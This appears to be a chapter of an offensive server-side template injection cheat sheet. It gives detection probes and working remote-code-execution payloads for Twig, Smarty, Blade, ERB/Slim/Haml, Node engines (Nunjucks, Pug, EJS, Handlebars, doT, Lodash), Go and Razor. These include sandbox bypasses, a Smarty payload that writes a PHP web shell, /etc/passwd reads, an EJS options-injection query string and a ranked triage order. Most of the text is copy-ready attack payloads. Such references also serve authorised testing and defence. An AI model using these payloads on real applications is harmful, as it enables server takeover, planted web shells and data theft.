# Other engines — Twig, Smarty, Blade, ERB/Slim/Haml, Node, Go, Razor

PHP, Ruby, JavaScript/Node, Go, and .NET engines. Jinja2/Mako/Tornado are in `04`;
Freemarker/Velocity/Thymeleaf/Groovy in `05`. Sources: [PortSwigger research](https://portswigger.net/research/server-side-template-injection),
[YesWeHack — RCE everywhere (2025)](https://www.yeswehack.com/learn-bug-bounty/server-side-template-injection-exploitation),
[HackTricks](https://book.hacktricks.xyz/pentesting-web/ssti-server-side-template-injection),
[PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection).

Legend: `‹…›` placeholder · `▸` technique · `⚑` gotcha · `★` high-signal.

---

## 1. Twig (PHP / Symfony)

**Detect:** `{{7*7}}`→49, `{{7*'7'}}`→49 (coerces, unlike Jinja2), `{{_self}}` →
`Twig\Template` object, `{{dump(app)}}` in dev.

**▸ T-1. `_self.env` callback (Twig ≤1.x).** Register a PHP function as a filter, then call.
```
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}       ★
{{_self.env.registerUndefinedFilterCallback("system")}}{{_self.env.getFilter("id")}}
```
Fixed/removed in [Twig 1.20.0](https://symfony.com/blog/security-release-twig-1-20-0) and
by the sandbox — but `_self` is "always available, even in sandboxed templates" in old
versions, which is exactly why Kettle flagged it.

**▸ T-2. `filter`/`map`/`sort`/`reduce` with a PHP callable (Twig 2.x/3.x).** ★ modern go-to.
```
{{['id']|map('system')|join}}         {{['id']|filter('system')}}
{{['id',0]|sort('passthru')}}         {{['id']|reduce('system','')}}
{{'id'|filter('system')}}
```

**▸ T-3. Sandboxed → `displayBlock` method call.** Invoke a method on a passed object.
```
{{_self.displayBlock("‹blk›",[],{"‹blk›":[‹userObj›,"‹vulnMethod›"]})}}
```

**▸ T-4. Symfony app object recon.** Leverage the Symfony context for info / further reach.
```
{{app.request.server.all|join(',')}}     {{app.request.cookie}}      {{dump(_context)}}
```

**▸ T-5. Quote-less char build (string filtering).** Build the command from engine data.
```
{%block U%}id000passthru{%endblock%}{%set x=block(_charset|first)|split(000)%}{{[x|first]|map(x|last)|join}}
```

**⚑ Sandbox bypasses.** When a custom sandbox (CMS) whitelists `filter`/`map`, it is
usually still escapable — e.g. [CVE-2025-66294 / Grav Twig sandbox bypass RCE](https://www.rapid7.com/db/modules/exploit/multi/http/grav_twig_ssti_sandbox_bypass_rce/)
reached RCE despite a custom sandbox blocking `registerUndefinedFilterCallback()`.
Plugin-level `Twig::render($input)` SSTI remains common ([CVE-2024-12583 — WP Twig plugin RCE + file read](https://feedly.com/cve/CVE-2024-45747)-style).

## 2. Smarty (PHP)

**Detect:** single braces `{ }`; `{$smarty.version}`; `{math equation="7*7"}`→49;
comment strip `a{*c*}b`→`ab`.

**▸ Sm-1. `{php}` / `{system}` (unsandboxed).**
```
{php}echo `id`;{/php}        {system('id')}        {if passthru('id')}{/if}
```

**▸ Sm-2. Static-method file read (sandboxed).**
```
{self::getStreamVariable("file:///etc/passwd")}
```

**▸ Sm-3. File write → web-shell (sandboxed).**
```
{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,"<?php passthru($_GET['cmd']);?>",self::clearConfig())}
```

**▸ Sm-4. `{function}`/`{call}` abuse.** Reach registered PHP callables when present.

## 3. Blade (PHP / Laravel)

Blade templates are normally compiled files, so **real Blade SSTI needs the app to render
user input as a Blade string** (`Blade::render()`, `Blade::compileString()`, a "custom
template" feature). `{{ }}` is HTML-escaped; `{!! !!}` is raw.

**▸ Bl-1. `@php` directive.**
```
@php system('id'); @endphp
```
**▸ Bl-2. Raw echo of a PHP call.**
```
{!! system('id') !!}        {{ system('id') }}   (output escaped, but the call still runs)
```

## 4. Ruby — ERB, Erubi, Slim, Haml

All effectively unsandboxed: Ruby has backticks, `%x()`, `system`, `IO.popen`, `Kernel.open("|cmd")`.

**▸ R-1. ERB backtick / `%x`.**  `<%= \`id\` %>`   `<%= %x(id) %>`
**▸ R-2. ERB method.**  `<%= system('id') %>`   `<%= IO.popen('id').read %>`   `<%= Kernel.open('|id').read %>`
**▸ R-3. Slim.**  `#{\`id\`}`  or a `ruby:` / `=` code line.
**▸ R-4. Haml.**  `#{\`id\`}`   `= \`id\``   `!= \`id\``
**⚑** In a Rails app, ERB SSTI (`render inline: params[:x]`) is pre-auth RCE — one of the
highest-value finds.

## 5. Node — Handlebars, Pug/Jade, EJS, Nunjucks, doT, Lodash

The universal Node pivot: climb to `Function` via `constructor.constructor`, then
`process.mainModule.require('child_process').execSync('id')`.

**▸ N-1. Nunjucks `range.constructor`.** ★
```
{{range.constructor("return global.process.mainModule.require('child_process').execSync('id')")()}}
```

**▸ N-2. Pug/Jade.**
```
#{global.process.mainModule.require('child_process').execSync('id')}
- var x = global.process.mainModule.require('child_process').execSync('id')
= global.process.mainModule.require('child_process').execSync('id')
```

**▸ N-3. EJS inline JS.**
```
<%= global.process.mainModule.require('child_process').execSync('id') %>
<%- global.process.mainModule.require('child_process').execSync('id') %>
```

**▸ N-4. EJS render-options injection ([CVE-2022-29078](https://nvd.nist.gov/vuln/detail/CVE-2022-29078)).**
Poison `outputFunctionName`/`escapeFunction`/`localsName`/`client` when options come from
user input (e.g. `res.render(view, req.query)`):
```
?settings[view options][outputFunctionName]=x;process.mainModule.require('child_process').execSync('id');//
```

**▸ N-5. Handlebars constructor/lookup chain.** No math; climb via helpers. Needs prototype
access (default-off since Handlebars 4.6/4.7 — see `07`). Conceptual full chain:
```
{{#with "s" as |s|}}{{#with (lookup s.sub "constructor") as |c|}}
  {{c.constructor "return process.mainModule.require('child_process').execSync('id')"}}
{{/with}}{{/with}}
```
See [PortSwigger Daily Swig — Handlebars RCE](https://portswigger.net/daily-swig/potential-remote-code-execution-vulnerability-uncovered-in-node-js-apps)
and the 2026 Handlebars advisory note in `07`.

**▸ N-6. doT `{{= }}` expression.**
```
{{=global.process.mainModule.require('child_process').execSync('id')}}
```

**▸ N-7. Lodash `_.template`.**
```
<%= global.process.mainModule.require('child_process').execSync('id') %>
```

**▸ N-8. Generic `constructor.constructor` (any `{{ }}` JS engine).**
```
{{''.constructor.constructor('return process.mainModule.require("child_process").execSync("id")')()}}
```

## 6. Go — text/template & html/template

Go SSTI is **gadget-limited**: templates can only touch *exported* fields/methods of the
data the handler passed, plus a fixed set of builtins. No arbitrary class loading.

**▸ Go-1. Dump the data object.**
```
{{.}}        {{printf "%+v" .}}        {{.Secret}}  {{.Config.DBPassword}}
```
**▸ Go-2. Call a reachable method (gadget RCE).**
```
{{.System "id"}}        {{call .Exec "id"}}       # only if such a method exists on the passed value
```
Real writeups chain a reachable method (e.g. `ChangePassword`) for impact — see
[Payatu — SSTI in Go](https://payatu.com/blog/ssti-in-golang/) and
[Oligo — Go SSTI](https://www.oligo.security/blog/safe-by-default-or-vulnerable-by-design-golang-server-side-template-injection).
**▸ Go-3. text/template XSS.** `text/template` does **not** HTML-escape, so reflected input
like `<script>alert(1)</script>` via `{{.}}` is XSS; `html/template` escapes it. Useful when
RCE gadgets are absent.
**⚑** Confirm with `{{printf "%d" 1337}}`→1337 or `{{len "ab"}}`→2; `{{7*7}}` is **not**
valid Go template syntax.

## 7. .NET — Razor

Real Razor SSTI needs the app to compile a user-controlled template string
(`RazorEngine.Razor.Parse`, `RazorLight`, a "custom email template" feature). Then it is
arbitrary C#.

**▸ Rz-1. Inline C#.**
```
@(7*7)        @{ System.Diagnostics.Process.Start("cmd","/c id"); }
@System.Diagnostics.Process.Start("/bin/bash","-c \"id\"")
```
**▸ Rz-2. No-quote char build.**
```
@{string x=null;int[]l={105,100};foreach(int c in l){x+=((char)c).ToString();}}@System.Diagnostics.Process.Start(x)
```
**⚑** RazorEngine's `IsolatedTemplateService`/sandbox has been escaped historically; when a
sandbox is present, hunt for a reachable .NET type that runs a process.

---

## Cross-engine triage order

1. PHP? Twig (`{{7*'7'}}`→49) → `filter/map/sort/reduce`; Smarty (single braces) →
   `{php}`/`{system}`; Blade → needs `Blade::render`.
2. Ruby? Any ERB/Slim/Haml eval ⇒ `` `id` `` or `%x(id)`.
3. Node? Nunjucks `range.constructor`, Pug/EJS/doT `child_process`, Handlebars prototype
   chain, EJS options injection.
4. Go? Dump `{{.}}`, hunt a command-running method; else XSS via `text/template`.
5. .NET? Razor inline C# when a template-string sink exists.
6. Blocked / sandboxed? → `07`. No output? → `08`. Escalate? → `09`. Copy-paste? → `10`.
